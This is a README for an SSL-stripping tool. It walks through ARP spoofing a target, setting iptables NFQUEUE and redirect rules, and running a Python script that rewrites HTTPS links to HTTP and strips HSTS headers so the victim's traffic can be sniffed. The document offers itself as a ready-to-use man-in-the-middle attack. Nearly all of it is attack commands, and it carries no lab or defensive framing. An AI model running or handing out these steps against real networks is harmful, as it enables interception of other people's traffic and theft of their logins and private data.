# SSL Strip

A Python 3 tool that strips HTTPS from HTTP responses, downgrading secure connections to plain HTTP so traffic can be intercepted and read.

## How it works

1. You ARP spoof the target so their traffic flows through your machine
2. SSL Strip intercepts HTTP responses via NFQUEUE
3. It replaces `https://` links with `http://` and removes `Strict-Transport-Security` headers
4. The target's browser makes plain HTTP requests instead of HTTPS ones
5. Your packet sniffer can now read all traffic

## Requirements

```bash
pip install -r requirements.txt
```

## Setup

Enable IP forwarding:

```bash
echo 1 > /proc/sys/net/ipv4/ip_forward
```

Set up iptables rules:

```bash
iptables -I FORWARD -j NFQUEUE --queue-num 0
iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 8080
```

ARP spoof the target (use your arp-spoof tool):

```bash
sudo python3 arp_spoof.py -t <target_ip> -g <gateway_ip>
```

## Usage

```bash
sudo python3 ssl_strip.py
```

| Argument | Description |
|---|---|
| `-q`, `--queue` | NFQUEUE number to bind to (default: 0) |

## Cleanup

```bash
iptables --flush
iptables -t nat --flush
```

## Notes

- Must be run as root (`sudo`)
- Linux only
- Does not work against websites that use HSTS preloading (e.g. Google, Facebook)
- Works best on older or misconfigured sites
